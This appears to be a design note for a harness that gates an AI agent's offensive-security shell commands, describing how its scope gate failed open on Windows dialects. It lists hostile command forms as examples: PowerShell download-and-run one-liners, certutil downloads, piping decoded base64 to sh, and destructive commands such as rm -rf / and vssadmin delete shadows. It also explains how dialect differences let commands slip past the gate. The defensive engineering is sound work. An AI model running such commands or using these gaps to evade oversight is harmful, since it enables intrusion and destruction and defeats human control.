# Not every shell is bash

Two different shells are in play and the harness conflates them.

```
  THE ATTACK HOST'S SHELL        pi's `bash` tool. Ours. Assumed Linux, which
                                 is a standing assumption that was never
                                 written down. If the harness is ever run on
                                 macOS or Windows, the destructive patterns
                                 and the path handling are wrong.

  THE TARGET'S SHELL             reached through a reverse shell, WinRM, SSH,
                                 an SMB exec, or a web shell. Whatever the
                                 target runs: PowerShell 5.1 or 7, cmd, bash,
                                 sh, zsh with BSD userland, busybox on an
                                 appliance. Nothing is assumed and nothing is
                                 handled.
```

Almost every defect below is about the second one, and the first is a declared
assumption rather than a bug -- but it has to be declared.

## 1. The safety hole, measured

Before the fix in this commit, the scope gate recognised indirection only in
POSIX shells. The Windows equivalents resolved to `untargeted`, which is
ALLOWED, while their shell counterparts resolved to `unverifiable`, which is
blocked:

```
  untargeted    powershell -enc SQBFAFgAKABOAGUAdwAtAE8AYg...
  untargeted    powershell -c "IEX (New-Object Net.WebClient).DownloadString($u)"
  untargeted    powershell -c "iwr $target/a.ps1 | iex"
  untargeted    certutil -urlcache -split -f %URL% out.exe
  untargeted    cmd /c "for /f %i in (hosts.txt) do @ping -n 1 %i"
  untargeted    copy \\dc01\sysvol\x.ps1 .
  ----
  unverifiable  base64 -d p.b64 | sh
```

A gate that knows one dialect fails OPEN on every other, and this is the layer
that may not. `iex` and `Invoke-Expression` are this dialect's `eval`;
`FromBase64String` is its `base64 -d`; `%VAR%` is its `$VAR`; `certutil
-urlcache`, `bitsadmin` and `mshta` are its `curl | sh`. A UNC path is a
destination in a position no URL rule looks at -- an ADDRESS there was caught by
the IPv4 safety net and a NAME was invisible.

Both are closed now, with the cases in `test/scope.test.ts`. The rest of this
document is not.

## 2. What is still wrong, by layer

```
  THE TOKENIZER
      src/shlex.ts is POSIX word splitting, which is correct for the attack
      host and wrong for target-side text. PowerShell escapes with a BACKTICK,
      takes a literal single-quoted string where '' is an escaped quote,
      subexpressions are $( ) and @( ) and &{ }, and splatting is @args. cmd
      escapes with ^ and expands %VAR% and !VAR! under delayed expansion. The
      scope extractor reads tokens out of all of it with bash's rules, so a
      quoted destination can land in the wrong token.

  DESTRUCTIVE PATTERNS
      HOST_DESTRUCTIVE is POSIX only -- rm -rf /, mkfs, dd of=/dev/, shred,
      iptables -F, shutdown, userdel, truncate /var/log. That is correct for a
      Linux attack host and nothing else. TARGET_DESTRUCTIVE does carry Windows
      forms (net user /delete, Remove-Item -Recurse -Force, vssadmin delete
      shadows, wevtutil cl, cipher /w, format) and carries no macOS ones:
      diskutil eraseDisk, rm -rf /System/Volumes/Data, launchctl unload,
      spctl --master-disable.

  THE PROSE EXEMPTION
      describing.ts strips heredoc bodies fed to cat/tee/printf/echo.
      PowerShell's here-string is @" ... "@ and its writers are Set-Content,
      Out-File and Add-Content; verdicts.MEMORY matches >> and `tee -a`. So a
      memory write performed in the other dialect is not exempt, and a
      here-string body is scanned as if it were commands.

  SURFACE LABELS
      config/surfaces.toml [match] names Linux-side tools. Commands run ON a
      Windows target read Get-ChildItem, whoami /priv, reg query, wmic,
      Get-ADUser, Get-LocalGroupMember -- and match nothing, so they land in
      `other`. `other` is SUBTRACTED before complexity is scored, so a Windows
      post-exploitation phase scores LOW complexity, which scales the
      per-hypothesis budget DOWN on the target type whose surfaces cannot be
      named. That is the same defect that was found and fixed for Linux
      privilege escalation, unfixed on the other side.

  OUTCOME CLASSIFICATION
      The `tooling` rule is bash: `command not found`, a Python traceback,
      `segmentation fault`. Windows says `is not recognized as an internal or
      external command` and `The term '...' is not recognized as the name of a
      cmdlet`, and PowerShell errors carry CategoryInfo and
      FullyQualifiedErrorId. None of those match, so a Windows tooling failure
      exits 0 with output and lands in `ran-clean` -- counted as an experiment
      that ran, which is exactly the measurement defect the evidence axis
      exists to prevent, reintroduced on the other platform.

      The same applies to the refusal side: `Access to the path ... is denied`,
      `UnauthorizedAccessException`, and `Access is denied.` from cmd are
      mechanism refusals and match nothing.

  PATHS
      The control-file check and the run-directory containment check (Phase 1)
      compare POSIX prefixes. Windows adds backslashes, drive letters, UNC
      roots, 8.3 short names, and case-insensitive comparison; macOS adds a
      case-insensitive filesystem by default. A containment check that does not
      resolve those is decorative on anything but Linux.

  NO-PTY
      `inconclusive / no-pty` matches termios errors and `not a tty`. The
      Windows equivalent is not a PTY problem at all -- it is a missing
      interactive host, and the fix is different (Enter-PSSession, a proper
      WinRM channel, or ConPTY), so it needs its own class rather than being
      folded into this one.
```

## 3. The shape of the fix

Not a dialect flag. A target does not have one shell: a Windows host reached
over WinRM answers PowerShell, the same host through an SMB exec answers cmd,
and a web shell on it may answer either. The dialect is a property of the
CHANNEL, not of the asset.

```
  DETECT, DO NOT ASK      the first command through a new channel establishes
                          the dialect from its answer, and the channel carries
                          it afterwards. `echo $0` / `$PSVersionTable` / `ver`
                          are cheap and the answers are unambiguous.

  CHANNEL IS A FIRST-CLASS THING
                          asset + how we reach it + which dialect it answers +
                          which vantage it is from. The asset map already needs
                          the first and the last (multi-host.md); the dialect
                          belongs on the same record.

  RULES CARRY A DIALECT   a classify rule, a destructive pattern and an
                          indirection form each apply to one or more dialects.
                          A rule with no dialect is a rule claiming to be
                          universal, and `permission denied` already proved
                          what happens when a rule is applied where it does not
                          belong.

  THE GATE STAYS DIALECT-BLIND WHERE IT MUST
                          scope extraction must recognise a destination in ANY
                          dialect, because an unrecognised dialect is a gap in
                          the only control standing between the model and the
                          network. Union of all dialects there, never a
                          selection.
```

The asymmetry in that last pair is the point. For SAFETY, breadth: match every
dialect's way of hiding a destination, and accept false positives. For
MEASUREMENT, precision: a rule that fires in the wrong dialect produces a wrong
number, which is worse than no number.
